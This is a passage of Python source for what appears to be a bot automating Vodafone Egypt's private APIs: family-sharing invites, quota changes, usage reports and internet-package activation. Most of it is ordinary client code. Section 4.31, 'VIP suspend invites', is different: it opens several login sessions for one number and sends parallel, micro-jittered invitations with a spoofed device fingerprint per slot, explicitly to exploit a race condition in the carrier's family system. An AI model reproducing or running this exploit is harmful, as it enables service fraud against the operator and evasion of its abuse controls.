                {"id": [{"schemeName": "MSISDN", "value": owner_msisdn}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member_phone}], "type": "Member"},
            ],
        },
        "type": "SendInvitation",
    }
    status, data, raw = await async_request(
        "POST", FAMILY_URL, headers=headers, json_body=payload, timeout=25
    )
    return status in (200, 201)


# ==============================================================================
#  4.28  قبول / إلغاء دعوة
# ==============================================================================
async def accept_invitation(member_token: str, member_phone: str, owner_msisdn: str) -> bool:
    headers = build_base_headers(
        {"api_id": "APP", "Authorization": f"Bearer {_clean_bearer(member_token)}", "msisdn": member_phone},
        fingerprint_msisdn=member_phone,
    )
    payload = {
        "category": [{"listHierarchyId": "TemplateID", "value": "47"}],
        "name": "FlexFamily",
        "parts": {
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": owner_msisdn}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member_phone}], "type": "Member"},
            ]
        },
        "type": "AcceptInvitation",
    }
    status, data, raw = await async_request(
        "PATCH", FAMILY_URL, headers=headers, json_body=payload, timeout=25
    )
    return status in (200, 201)


async def cancel_invitation(token: str, owner_msisdn: str, member_phone: str) -> bool:
    headers = build_base_headers(
        {"Authorization": f"Bearer {_clean_bearer(token)}", "msisdn": owner_msisdn},
        fingerprint_msisdn=owner_msisdn,
    )
    payload = {
        "category": [{"listHierarchyId": "TemplateID", "value": "0"}],
        "createdBy": {"value": "MobileApp"},
        "name": "FlexFamily",
        "parts": {
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": member_phone}], "type": "Member"},
                {"id": [{"schemeName": "MSISDN", "value": owner_msisdn}], "type": "Owner"},
            ]
        },
        "type": "CancelInvitation",
    }
    status, data, raw = await async_request(
        "PATCH", FAMILY_URL, headers=headers, json_body=payload, timeout=25
    )
    return status in (200, 201)


# ==============================================================================
#  4.29  تعديل نسبة العضو / حذف عضو
# ==============================================================================
async def update_quota(token: str, owner_msisdn: str, member_phone: str, percentage: int) -> bool:
    headers = build_base_headers(
        {"Authorization": f"Bearer {_clean_bearer(token)}", "msisdn": owner_msisdn},
        fingerprint_msisdn=owner_msisdn,
    )
    payload = {
        "category": [{"listHierarchyId": "TemplateID", "value": "47"}],
        "createdBy": {"value": "MobileApp"},
        "parts": {
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "quotaDist1", "type": "percentage", "value": str(percentage)}
                ]
            },
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": owner_msisdn}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member_phone}], "type": "Member"},
            ],
        },
        "type": "QuotaRedistribution",
    }
    status, data, raw = await async_request(
        "PATCH", FAMILY_URL, headers=headers, json_body=payload, timeout=25
    )
    return status in (200, 201)


async def remove_member(token: str, owner_msisdn: str, member_phone: str) -> bool:
    headers = build_base_headers(
        {"Authorization": f"Bearer {_clean_bearer(token)}", "msisdn": owner_msisdn},
        fingerprint_msisdn=owner_msisdn,
    )
    payload = {
        "category": [{"listHierarchyId": "TemplateID", "value": "47"}],
        "createdBy": {"value": "MobileApp"},
        "parts": {
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "Disconnect", "value": "0"},
                    {"characteristicName": "LastMemberDeletion", "value": "1"},
                ]
            },
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": owner_msisdn}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member_phone}], "type": "Member"},
            ],
        },
        "type": "FamilyRemoveMember",
    }
    status, data, raw = await async_request(
        "PATCH", FAMILY_URL, headers=headers, json_body=payload, timeout=25
    )
    if status in (200, 201):
        return True
    status2, _, _ = await async_request("POST", FAMILY_URL, headers=headers, json_body=payload, timeout=25)
    return status2 in (200, 201)
    

# ==============================================================================
#  4.30  رصيد المالك المتبقي واستهلاك الأعضاء
# ==============================================================================
async def get_owner_remaining(token: str, phone: str) -> Optional[float]:
    """جلب الفليكس المتبقي لصاحب العيلة."""
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {token}",
            "msisdn": phone,
            "api-host": "usageConsumptionHost",
            "useCase": "aggregated",
        }
    )
    status, data, raw = await async_request(
        "GET",
        f"{VODAFONE_API}/usage/usageConsumptionReport",
        headers=headers,
        params={"@type": "aggregated", "bucket.product.publicIdentifier": phone},
        timeout=20,
    )
    if status != 200 or not data:
        return None

    values: List[float] = []

    def walk(obj: Any) -> None:
        if isinstance(obj, dict):
            if isinstance(obj.get("remainingValue"), dict):
                amt = obj["remainingValue"].get("amount")
                if isinstance(amt, (int, float)):
                    values.append(float(amt))
            for v in obj.values():
                walk(v)
        elif isinstance(obj, list):
            for it in obj:
                walk(it)

    walk(data)
    return max(values) if values else None


async def get_member_consumption(token: str, owner_phone: str, member_phone: str) -> Optional[float]:
    """استهلاك عضو معيّن من باقة العيلة."""
    headers = build_base_headers(
        {
            "Authorization": f"Bearer {token}",
            "msisdn": owner_phone,
            "api-host": "usageConsumptionHost",
            "useCase": "aggregated",
        }
    )
    status, data, raw = await async_request(
        "GET",
        f"{VODAFONE_WEB}/usage/usageConsumptionReport",
        headers=headers,
        params={
            "bucket.product.publicIdentifier": owner_phone,
            "@type": "aggregated",
            "relatedParty.id": member_phone,
        },
        timeout=20,
    )
    if status != 200 or not data:
        return None

    used: List[float] = []

    def walk(obj: Any) -> None:
        if isinstance(obj, dict):
            for key in ("usedValue", "consumedValue"):
                v = obj.get(key)
                if isinstance(v, dict) and isinstance(v.get("amount"), (int, float)):
                    used.append(float(v["amount"]))
            for v in obj.values():
                walk(v)
        elif isinstance(obj, list):
            for it in obj:
                walk(it)

    walk(data)
    return sum(used) if used else None


# ==============================================================================
#  4.31  تعليق دعوتين VIP (Micro-Jitter + Smart Token Pool)
# ==============================================================================
SENDONLY_TOKEN_POOL: Dict[str, List[Tuple[str, float]]] = defaultdict(list)


async def _send_invite_mobile(
    session: aiohttp.ClientSession,
    sem: asyncio.Semaphore,
    owner: str,
    member: str,
    token: str,
    percentage: int,
    slot_idx: int,
    jitter: float,
) -> Dict[str, Any]:
    if jitter > 0:
        await asyncio.sleep(jitter)
    headers = build_base_headers({"Authorization": token, "msisdn": owner})
    fp = get_sticky_fingerprint(f"{owner}_slot_{slot_idx}")
    headers["device-id"] = fp["device_id"]
    headers["digitalId"] = fp["digital_id"]
    headers["x-agent-device"] = fp["device_model"]
    payload = {
        "category": [
            {"listHierarchyId": "PackageID", "value": "523"},
            {"listHierarchyId": "TemplateID", "value": "47"},
            {"listHierarchyId": "TierID", "value": "523"},
        ],
        "parts": {
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "quotaDist1", "type": "percentage", "value": str(percentage)}
                ]
            },
            "member": [
                {"id": [{"schemeName": "MSISDN", "value": owner}], "type": "Owner"},
                {"id": [{"schemeName": "MSISDN", "value": member}], "type": "Member"},
            ],
        },
        "type": "SendInvitation",
    }
    async with sem:
        try:
            async with session.post(FAMILY_URL, headers=headers, json=payload, timeout=14) as resp:
                return {"success": resp.status in (200, 201), "status_code": resp.status, "source": "mobile"}
        except Exception as exc:  # noqa: BLE001
            return {"success": False, "status_code": 0, "source": "mobile", "error": str(exc)}


async def _send_invite_web(
    session: aiohttp.ClientSession,
    sem: asyncio.Semaphore,
    owner: str,
    member: str,
    token: str,
    percentage: int,
    jitter: float,
) -> Dict[str, Any]:
    if jitter > 0:
        await asyncio.sleep(jitter)
    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36",
        "Accept": "application/json",
        "Content-Type": "application/json",
        "msisdn": owner,
        "Accept-Language": "AR",
        "Authorization": token,
        "clientId": "WebsiteConsumer",
        "Origin": "https://web.vodafone.com.eg",
        "Referer": "https://web.vodafone.com.eg/spa/familySharing",
    }
    payload = {
        "name": "FlexFamily",
        "type": "SendInvitation",
        "category": [
            {"value": "523", "listHierarchyId": "PackageID"},
            {"value": "47", "listHierarchyId": "TemplateID"},
            {"value": "523", "listHierarchyId": "TierID"},
            {"value": "percentage", "listHierarchyId": "familybehavior"},
        ],
        "parts": {
            "member": [
                {"id": [{"value": owner, "schemeName": "MSISDN"}], "type": "Owner"},
                {"id": [{"value": member, "schemeName": "MSISDN"}], "type": "Member"},
            ],
            "characteristicsValue": {
                "characteristicsValue": [
                    {"characteristicName": "quotaDist1", "value": str(percentage), "type": "percentage"}
                ]
            },
        },
    }
    async with sem:
        try:
            async with session.post(FAMILY_URL_WEB, headers=headers, json=payload, timeout=14) as resp:
                return {"success": resp.status in (200, 201), "status_code": resp.status, "source": "web"}
        except Exception as exc:  # noqa: BLE001
            return {"success": False, "status_code": 0, "source": "web", "error": str(exc)}


async def send_invites_batch(
    owner: str, member: str, tokens: List[str], percentage: int, count: int
) -> List[Dict[str, Any]]:
    """إرسال دفعة دعوات متوازية بتأخير دقيق (Micro-Jitter)."""
    if not tokens:
        return []
    session = await get_aiohttp_session()
    sem = asyncio.Semaphore(16)
    tasks = []
    half = max(count // 2, 1)

    for i in range(half):
        token = tokens[i % len(tokens)]
        jitter = (i // 4) * 0.015
        tasks.append(
            _send_invite_mobile(session, sem, owner, member, token, percentage, i % len(tokens), jitter)
        )
    for i in range(half, count):
        token = tokens[i % len(tokens)]
        jitter = ((i - half) // 4) * 0.015
        tasks.append(_send_invite_web(session, sem, owner, member, token, percentage, jitter))

    results = await asyncio.gather(*tasks, return_exceptions=True)
    return [
        {"success": False, "status_code": 0, "error": str(r)} if isinstance(r, Exception) else r
        for r in results
    ]


async def vip_suspend_invites(
    owner: str, member: str, password: str, percentage: int = 10, count: int = 4
) -> Dict[str, Any]:
    """
    تعليق دعوتين VIP: بيفتح توكنات إضافية للرقم ويبعت دعوات متتالية
    عشان يستغل Race Condition في نظام العيلة.
    """
    tokens: List[str] = []
    for _ in range(min(count, 4)):
        try:
            token, _ = await login_vodafone(owner, password, "main")
            tokens.append(token)
        except Exception:
            pass
    if not tokens:
        return {"success": False, "message": "❌ فشل فتح جلسات للرقم."}

    results = await send_invites_batch(owner, member, tokens, percentage, max(count, 2))
    ok = sum(1 for r in results if r.get("success"))
    return {
        "success": ok > 0,
        "ok": ok,
        "total": len(results),
        "message": f"🚀 تم إرسال {ok} دعوة ناجحة من {len(results)} محاولة.",
    }


# ==============================================================================
#  4.32  محرك الإنترنت (Plus / Extreme / Apps / MI)
# ==============================================================================

async def get_internet_packages(token: str, phone: str, kind: str = "plus") -> List[Dict[str, Any]]:
    """جلب كتالوج الإنترنت الحي وتقسيمه حسب نوع الباقة (plus/extreme/apps/mi)."""
    catalog = await fetch_internet_catalog(token, phone)
    return parse_internet_packages(catalog, kind)


async def fetch_internet_catalog(token: str, phone: str) -> List[Dict[str, Any]]:
    """
    الطلب 1 — كتالوج منتجات الإنترنت من web.vodafone.com.eg.
    النوع الموحّد MIProducts بيرجّع كل المنتجات (Plus / Extreme / Apps / MI).
    بنبعت subscriptionId الخاص بالباقة الأساسية النشطة زي الويب بالظبط،
    لأن فودافون بتغيّر العروض المؤهلة حسب الباقة الحالية للخط.
    """
    subscription_id = await _active_mi_subscription_id(token, phone)
    params: Dict[str, Any] = {"type": "MIProducts", "customerAccountId": phone}
    if subscription_id:
        params["subscriptionId"] = subscription_id

    web_headers = build_web_headers(phone, token, lang="EN", referer=MI_MANAGEMENT_REFERER)
    status, data, raw = await async_request(
        "GET", EPO_URL_WEB, headers=web_headers, params=params, timeout=30
    )
    if status == 200 and isinstance(data, list) and data:
        return data
    logger.warning(
        "[NET_CATALOG] web status=%s subscription=%s",
        status,
        bool(subscription_id),
    )

    # توافق مع الريكوست القديم على سيرفر الموبايل لو بوابة الويب لم ترجّع بيانات
    mob_headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "EligibleProductOfferingHost",
            "useCase": "MIProducts",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    for ptype in ("MIProducts", "PlusProducts", "ExtremeProducts", "AppsProducts"):
        params["type"] = ptype
        status, data, raw = await async_request(
            "GET", EPO_URL, headers=mob_headers, params=params, timeout=25
        )
        if status == 200 and isinstance(data, list) and data:
            return data
    return []


def _internet_chars(node: Any) -> Dict[str, str]:
    """قراءة آمنة لخصائص المنتج بأشكالها القديمة والجديدة."""
    out: Dict[str, str] = {}
    if not isinstance(node, dict):
        return out

    def put(k: Any, v: Any) -> None:
        if k is not None and v not in (None, ""):
            out.setdefault(str(k).strip().lower(), str(v).strip())

    for key, value in node.items():
        if isinstance(value, (str, int, float)):
            put(key, value)

    for key in ("characteristic", "characteristics", "productCharacteristic"):
        block = node.get(key)
        if isinstance(block, dict):
            vals = block.get("characteristicsValue") or block.get("characteristicValue")
            if isinstance(vals, list):
                for ch in vals:
                    if isinstance(ch, dict):
                        put(ch.get("characteristicName") or ch.get("name"), ch.get("value"))
            for k, v in block.items():
                if not isinstance(v, (dict, list)):
                    put(k, v)
        elif isinstance(block, list):
            for ch in block:
                if isinstance(ch, dict):
                    put(ch.get("name") or ch.get("characteristicName"), ch.get("value"))
    return out


def _internet_price(node: Any) -> Optional[Any]:
    """
    اختيار سعر العميل وليس أول قيمة طارئة: نتجاهل أسعار TAX وناخد أول سعر
    غير ضريبي ظاهر في الكتالوج الحي (PRE/POST حسب الأهلية).
    """
    candidates: List[Tuple[bool, float]] = []

    def scan(obj: Any, tax_hint: bool = False) -> None:
        if isinstance(obj, dict):
            # فودافون بيستخدم taxIncludedAmount كاسم حقل حتى لسعر العميل،
            # فالاعتماد على معرّف السعر (PRICE_PRE_TAX) أدق من اسم الحقل.
            tax_hint = tax_hint or "TAX" in str(obj.get("id") or "").upper()
            for key, value in obj.items():
                if isinstance(value, dict):
                    if "value" in value and isinstance(value["value"], (int, float)):
                        candidates.append((tax_hint, float(value["value"])))
                    else:
                        scan(value, tax_hint)
                elif isinstance(value, list):
                    for item in value:
                        scan(item, tax_hint)
                elif isinstance(value, (int, float)) and "price" in str(key).lower():
                    candidates.append((tax_hint, float(value)))
        elif isinstance(obj, list):
            for item in obj:
                scan(item, tax_hint)

    for key in ("price", "productPrice", "productOfferingPrice", "itemPrice", "prices"):
        if node.get(key) is not None:
            scan(node[key])
    scan(node.get("characteristic") or {})

    normal = [v for is_tax, v in candidates if not is_tax and v > 0]
    if normal:
        return int(normal[0]) if float(normal[0]).is_integer() else normal[0]
    taxed = [v for is_tax, v in candidates if v > 0]
    return taxed[0] if taxed else None


def classify_internet_product(product_id: str, name: str, label: str = "") -> str:
    """تقسيم منتجات الكتالوج الحي على أزرار القائمة الموجودة.

    ترتيب الفحص مهم: باقات Extreme بتحمل LABEL فيه "MI" أيضاً، وباقات Plus
    الجديدة (FlexGrace/Combo) بتظهر بأسماء "Plus 37/69/..." وليس بكلمة Plus
    في الـ ID، لذلك لازم Extreme وPlus يتفحصوا قبل تصنيف MI الافتراضي.
    """
    pid = str(product_id or "").upper()
    title = str(name or "").upper()
    text = f"{pid} {title}"
    label_tokens = {
        token.strip().upper()
        for token in re.split(r"[,/|]", str(label or ""))
        if token.strip()
    }

    # 1) التطبيقات: أسماء صريحة لا تتداخل مع Plus/Extreme.
    if (
        any(k in text for k in ("WATCHIT", "YOUTUBE", "PUBG", "TIKTOK", "BEIN", "PLAY BUNDLE"))
        or label_tokens.intersection({"APPS", "SOCIAL", "VIDEO", "MUSIC", "STREAMING"})
    ):
        return "apps"

    # 2) Extreme قبل MI: الـ LABEL بيحتوي على "MI" و"ExtremeMI" مع بعض.
    if "EXTREME" in text or any("EXTREME" in token for token in label_tokens):
        return "extreme"

    # 3) Plus: "New Plus" في الاسم، أو باقات FlexGrace/Combo بأسماء Plus 37/69/...
    if (
        title.startswith("PLUS ")
        or "NEW PLUS" in text
        or "VODAFONE PLUS" in text
        or pid.startswith(("PLUS_", "MI_XC_CMBO", "MI_BA_XC_"))
        or "PLUSPORTFOLIO" in label_tokens
        or "MIBUNDLE" in label_tokens
    ):
        return "plus"

    # 4) الباقي: باقات MI اليومية/الأساسية.
    return "mi"


def parse_internet_packages(data: Any, kind: str = "plus") -> List[Dict[str, Any]]:
    """تحليل رد الكتالوج الجديد مع قراءة CommercialID/TechnicalID/EncProductID من parts.productOffering."""
    found: List[Dict[str, Any]] = []
    seen = set()

    def extract_id_value(id_list: List[Any], scheme_name: str) -> str:
        """استخراج قيمة معرف بمعرّف schemeName معين من قائمة id."""
        if not isinstance(id_list, list):
            return ""
        for item in id_list:
            if not isinstance(item, dict):
                continue
            scheme = str(item.get("schemeName") or item.get("schemeID") or "").strip().lower()
            if scheme == scheme_name.lower():
                return str(item.get("value") or "").strip()
        return ""

    def extract_char_value(chars_list: List[Any], char_name: str) -> str:
        """استخراج قيمة خاصية باسم معين من قائمة الخصائص."""
        if not isinstance(chars_list, list):
            return ""
        for item in chars_list:
            if isinstance(item, dict) and str(item.get("characteristicName") or "").strip().lower() == char_name.lower():
                return str(item.get("value") or "").strip()
        return ""

    def extract_price(price_list: List[Any]) -> Optional[float]:
        """استخراج السعر من قائمة الأسعار (تجاهل أسعار الضرائب)."""
        if not isinstance(price_list, list):
            return None
        for price_item in price_list:
            if not isinstance(price_item, dict):
                continue
            orig = price_item.get("originalPrice")
            if isinstance(orig, dict) and isinstance(orig.get("value"), (int, float)):
                return float(orig["value"])
            amount = (price_item.get("price") or {}).get("taxIncludedAmount") if isinstance(price_item.get("price"), dict) else None
            if isinstance(amount, dict) and isinstance(amount.get("value"), (int, float)):
                return float(amount["value"])
        return None

    def consider_product_offering(offering: Dict[str, Any]) -> None:
        """تحليل منتج واحد من كتالوج الإنترنت الجديد."""
        if not isinstance(offering, dict):
            return

        # استخراج المعرفات من id[]
        id_list = offering.get("id") or []
        commercial_id = extract_id_value(id_list, "CommercialID")
        technical_id = extract_id_value(id_list, "TechnicalID")
        enc_product_id = extract_id_value(id_list, "EncProductID")

        product_id = commercial_id or technical_id or enc_product_id or ""
        name = str(offering.get("name") or offering.get("desc") or product_id or "").strip()
        desc = str(offering.get("desc") or offering.get("description") or "")[:120]
        status = str(offering.get("status") or "").strip()
        prod_type = str(offering.get("type") or "").strip()

        # التقنية هي المفتاح الفريد الحقيقي؛ نفس الـ CommercialID ممكن يتكرر بأكثر من مدة/سعر.
        unique_id = technical_id or enc_product_id or product_id
        if not unique_id or not name or unique_id in seen:
            return
        seen.add(unique_id)

        # استخراج الخصائص من specification.characteristicsValue[]
        spec = offering.get("specification") or {}
        chars_list = spec.get("characteristicsValue") or []
        if isinstance(chars_list, dict):
            chars_list = chars_list.get("characteristicsValue") or []

        quota = extract_char_value(chars_list, "QUOTA")
        uom = extract_char_value(chars_list, "UOM") or ""
        duration = extract_char_value(chars_list, "DURATION") or ""
        label = extract_char_value(chars_list, "LABEL")
        migrate_flag = extract_char_value(chars_list, "MIGRATE_FLAG")
        matrix_flag = extract_char_value(chars_list, "MATRIX_FLAG")
        is_repurchasable = extract_char_value(chars_list, "IsRepurchase").upper() == "Y"

        migration_type = ""
        terms = offering.get("productOfferingTerm") or []
        if isinstance(terms, dict):
            terms = [terms]
        if isinstance(terms, list):
            for term in terms:
                if not isinstance(term, dict):
                    continue
                if str(term.get("name") or "").strip().lower() == "migrationtype":
                    migration_type = str(term.get("status") or term.get("value") or "").strip()
                    break

        if quota and uom and uom.upper() not in str(quota).upper():
            quota = f"{quota} {uom}"

        # استخراج السعر من price[]
        price_list = offering.get("price") or []
        price = extract_price(price_list)
        if price is None:
            price = _internet_price(offering)

        # تحديد نوع الباقة
        kind_class = classify_internet_product(product_id, name, label)

        # تحديد ما إذا كانت باقة ترحيل (FlexGrace) أو تحويل بين الباقات
        is_migration = bool(migration_type) or "FLEXGRACE" in f"{product_id} {name}".upper()

        found.append(
            {
                "index": len(found) + 1,
                "id": product_id,
                "commercial_id": commercial_id or product_id,
                "technical_id": technical_id or commercial_id or product_id,
                "name": name[:60],
                "desc": desc,
                "price": price,
                "quota": str(quota),
                "duration": duration,
                "label": label,
                "charge_from_event": "",
                "encProductId": enc_product_id,
                "kind": kind_class,
                "is_migration": is_migration,
                "migration_type": migration_type,
                "migrate_flag": migrate_flag,
                "matrix_flag": matrix_flag,
                "is_repurchasable": is_repurchasable,
                "status": status,
                "type": prod_type,
                "raw": offering,
            }
        )

    # تمرير على جميع العناصر في الاستجابة
    if isinstance(data, list):
        for group in data:
            if not isinstance(group, dict):
                continue
            parts = group.get("parts") or {}
            if not isinstance(parts, dict):
                continue
            offerings = parts.get("productOffering") or []
            if isinstance(offerings, dict):
                offerings = [offerings]
            if isinstance(offerings, list):
                for offering in offerings:
                    consider_product_offering(offering)

    filtered = [p for p in found if p["kind"] == kind] if kind in ("plus", "extreme", "apps", "mi") else found
    result = filtered[:20]
    for i, p in enumerate(result, 1):
        p["index"] = i
    return result



async def activate_internet_package(token: str, phone: str, package: Dict[str, Any]) -> Dict[str, Any]:
    """
    تفعيل منتج إنترنت من الكتالوج الحي عبر ريكوست MIProfile المحدث.
    - التفعيل الجديد: action=add + TechnicalID + EncProductID من الكتالوج.
    - تجديد عرض MI: action=add + MigrationType=Repurchase مع نفس معرّفات الباقة النشطة.
    """
    web_headers = build_web_headers(phone, token, lang="EN", referer=MI_MANAGEMENT_REFERER)
    name = str(package.get("name") or package.get("id") or "الباقة")
    is_renewal = bool(package.get("is_renewal"))
    technical_id = str(package.get("technical_id") or package.get("id") or "").strip()
    enc_product_id = str(package.get("encProductId") or "").strip()

    # لو الباقة جاية من كاش قديم بدون TechnicalID/EncProductID، نحدّثها من المصدر الحي.
    if not enc_product_id or not str(package.get("technical_id") or "").strip():
        if is_renewal:
            for item in await _get_mi_profile_items(token, phone):
                summary = _mi_profile_summary(item)
                if summary and summary["id"] == technical_id:
                    enc_product_id = summary["encProductId"]
                    break
        else:
            catalog = await fetch_internet_catalog(token, phone)
            for candidate in parse_internet_packages(catalog, str(package.get("kind") or "plus")):
                if technical_id in {
                    str(candidate.get("technical_id") or ""),
                    str(candidate.get("commercial_id") or ""),
                    str(candidate.get("id") or ""),
                }:
                    technical_id = str(candidate.get("technical_id") or candidate.get("id") or technical_id)
                    enc_product_id = str(candidate.get("encProductId") or "")
                    break

    if not technical_id or not enc_product_id:
        return {
            "success": False,
            "message": "❌ بيانات الباقة غير مكتملة (TechnicalID / EncProductID). حدّث قائمة الباقات وجرّب تاني.",
        }

    characteristics: List[Dict[str, str]] = [
        {"name": "ExecutionType", "value": "Sync"},
        {"name": "LangId", "value": "en"},
    ]
    migration_type = str(package.get("migration_type") or "").strip()
    if migration_type:
        characteristics.append({"name": "MigrationType", "value": migration_type})
    elif is_renewal:
        characteristics.append({"name": "MigrationType", "value": "Repurchase"})
    if not is_renewal and str(package.get("migrate_flag") or "").upper() == "Y":
        characteristics.append({"name": "OneStepMigrationFlag", "value": "Y"})

    product: Dict[str, Any] = {
        "@type": "MI",
        "id": technical_id,
        "encProductId": enc_product_id,
        "relatedParty": [{"id": phone, "name": "MSISDN", "role": "Subscriber"}],
        "characteristic": characteristics,
    }

    payload = {
        "channel": {"name": "MobileApp"},
        "orderItem": [{"action": "add", "product": product}],
        "@type": "MIProfile",
    }

    logger.info(
        "[NET_ACTIVATE] phone=%s id=%s enc=%s renewal=%s chars=%s",
        mask_phone(phone),
        technical_id,
        f"{enc_product_id[:8]}...",
        is_renewal,
        [c["name"] for c in characteristics],
    )

    # محاولة الطلب مع إعادة المحاولة عند كود 429 (Rate Limit)
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL_WEB, headers=web_headers, json_body=payload, timeout=35
    )
    retry_count = 0
    while status == 429 and retry_count < 3:
        await asyncio.sleep(2 + retry_count)
        status, data, raw = await async_request(
            "POST", PRODUCT_ORDER_URL_WEB, headers=web_headers, json_body=payload, timeout=35
        )
        retry_count += 1

    reason = ""
    code = ""
    if isinstance(data, dict):
        reason = str(data.get("reason") or data.get("message") or data.get("errorDescription") or "")
        code = str(data.get("code") or data.get("errorCode") or "")
    logger.info(
        "[NET_ACTIVATE] web status=%s code=%s reason=%s",
        status, code, reason[:160],
    )
    # فودافون بترجّع 201 "Completed" في حالة النجاح، أو 1008 "Success With Grace" في حالة الترحيل
    reason_lower = reason.strip().lower()
    if status in (200, 201, 202, 204) or code == "1008" or reason_lower in {"success with grace", "completed"}:
        suffix = " (Grace)" if code == "1008" or "grace" in reason_lower else ""
        verb = "تجديد" if is_renewal else "تفعيل"
        return {"success": True, "message": f"✅ تم {verb} {name} بنجاح{suffix} 🎉"}
    if code == "2252":
        return {"success": False, "message": "❌ رصيدك غير كافٍ لتفعيل الباقة. اشحن الخط وجرّب تاني."}
    if code == "2255":
        return {"success": False, "message": "❌ الخط في حالة Grace؛ اشحن الخط الأول وجرّب تاني."}
    if code == "2251":
        return {
            "success": False,
            "message": (
                "❌ فودافون رفضت العملية: الباقة غير متوافقة مع الباقة الحالية للخط (2251).\n"
                "جرّب باقة تانية، أو ألغِ الباقة الحالية الأول ثم فعّل الباقة الجديدة."
            ),
        }

    # fallback على سيرفر الموبايل بنفس الـ payload المُجدّد (مع إعادة المحاولة عند 429)
    mob_headers = build_base_headers(
        {
            "Authorization": f"Bearer {_clean_bearer(token)}",
            "msisdn": phone,
            "api-host": "ProductOrderingManagement",
            "useCase": "MIProfile",
            "api-version": "v2",
        },
        fingerprint_msisdn=phone,
    )
    status, data, raw = await async_request(
        "POST", PRODUCT_ORDER_URL, headers=mob_headers, json_body=payload, timeout=35
    )
    retry_count = 0
    while status == 429 and retry_count < 3:
        await asyncio.sleep(2 + retry_count)
        status, data, raw = await async_request(
            "POST", PRODUCT_ORDER_URL, headers=mob_headers, json_body=payload, timeout=35
        )
        retry_count += 1
    if status in (200, 201, 202, 204):
        verb = "تجديد" if is_renewal else "تفعيل"
        return {"success": True, "message": f"✅ تم {verb} {name} بنجاح 🎉"}
    if isinstance(data, dict):
        reason = str(data.get("reason") or data.get("message") or data.get("errorDescription") or "")
        if str(data.get("code") or data.get("errorCode") or "") == "1008" or "success with grace" in reason.lower():
            verb = "تجديد" if is_renewal else "تفعيل"
            return {"success": True, "message": f"✅ تم {verb} {name} بنجاح (Grace) 🎉"}
    return {"success": False, "message": f"❌ فشل التفعيل (كود {status}) {reason[:120]}"}



def _profile_id_value(ids: Any, scheme: str) -> str:
    """استخراج EncProductID / TechnicalID من قائمة id بأي شكل من أشكال الرد."""
    if not isinstance(ids, list):
        return ""
    target = scheme.strip().lower()
    for item in ids:
        if not isinstance(item, dict):
            continue
        name = str(item.get("schemeName") or item.get("schemeID") or "").strip().lower()
        if name == target:
            return str(item.get("value") or "").strip()
    return ""


def _mi_profile_summary(item: Any) -> Optional[Dict[str, Any]]:
    """تحويل عنصر MIProfile خام إلى شكل موحّد آمن للاستخدام في التجديد والإلغاء."""
    if not isinstance(item, dict):
        return None
    product_id = str(item.get("id") or "").strip()
    offering = item.get("productOffering")
    if isinstance(offering, list) and offering:
        offering = offering[0]
    if not isinstance(offering, dict):
        offering = {}
    enc_product_id = str(offering.get("encProductId") or "").strip()
    if not enc_product_id:
        enc_product_id = _profile_id_value(offering.get("id"), "EncProductID")
    if not product_id or not enc_product_id:
        return None

    spec = item.get("productSpecification") if isinstance(item.get("productSpecification"), dict) else {}
    name = str(spec.get("name") or item.get("description") or item.get("name") or product_id)
    status = str(item.get("status") or "").strip()
    chars = _internet_chars(item)

    terms = item.get("productTerm") or []
    term = terms[0] if isinstance(terms, list) and terms and isinstance(terms[0], dict) else {}
    quota = term.get("quota") if isinstance(term.get("quota"), dict) else {}
    valid_for = term.get("validFor") if isinstance(term.get("validFor"), dict) else {}

    # الويب بيقرأ أول عنصر في productPrice مباشرةً: $.productPrice[0].price.taxIncludedAmount.value
    amount: Any = None
    for price in item.get("productPrice") or []:
        if not isinstance(price, dict):
            continue
        val = ((price.get("price") or {}).get("taxIncludedAmount") or {}).get("value")
        if val not in (None, ""):
            amount = val
            break
    if amount is None:
        amount = _internet_price(item)

    first_class = chars.get("firstclass", "").upper()
    matrix_flag = chars.get("matrix_flag", "").upper()
    # الويب بيعتبر الباقة أساسية لو FirstClass=TARIFF (أو BASIC في بعض الردود)،
    # وMATRIX_FLAG=Y مؤشر إضافي على باقة أساسية قابلة للاستبدال.
    is_basic = first_class in {"BASIC", "TARIFF"} or matrix_flag == "Y"
    is_active = status.lower() not in {"grace", "deactive", "expired", "cancelled", "canceled", "suspended"}
    is_repurchasable = chars.get("isrepurchase", "").upper() == "Y"

    return {
        "id": product_id,
        "technical_id": product_id,
        "encProductId": enc_product_id,
        "name": name,
        "status": status,
        "price": amount,
        "renewal_date": str(valid_for.get("endDateTime") or chars.get("quota_expiry") or ""),
        "quota": str(quota.get("amount") if quota.get("amount") is not None else chars.get("quota", "")),
        "is_basic": is_basic,
        "matrix_flag": matrix_flag,
        "is_active": is_active,
        "is_repurchasable": is_repurchasable,
        "raw": item,
    }


async def _get_mi_profile_items(token: str, msisdn: str) -> List[Dict[str, Any]]:
    """جلب منتجات MIProfile النشطة/القديمة للخط من بوابة الويب."""
    web_headers = build_web_headers(msisdn, token, lang="EN", referer=MI_MANAGEMENT_REFERER)
    params = {"relatedParty.id": msisdn, "place.@referredType": "Local", "@type": "MIProfile"}
    status, data, raw = await async_request(
        "GET", MI_PROFILE_URL_WEB, headers=web_headers, params=params, timeout=25
    )
    if status == 200 and isinstance(data, list):
        return [item for item in data if isinstance(item, dict)]
    logger.warning("[NET_MI] profile status=%s", status)
    return []


async def _active_mi_subscription_id(token: str, msisdn: str) -> str:
    """معرّف الباقة الأساسية النشطة اللي فودافون بتستخدمه في subscriptionId."""
    try:
        summaries = [s for s in (_mi_profile_summary(i) for i in await _get_mi_profile_items(token, msisdn)) if s]
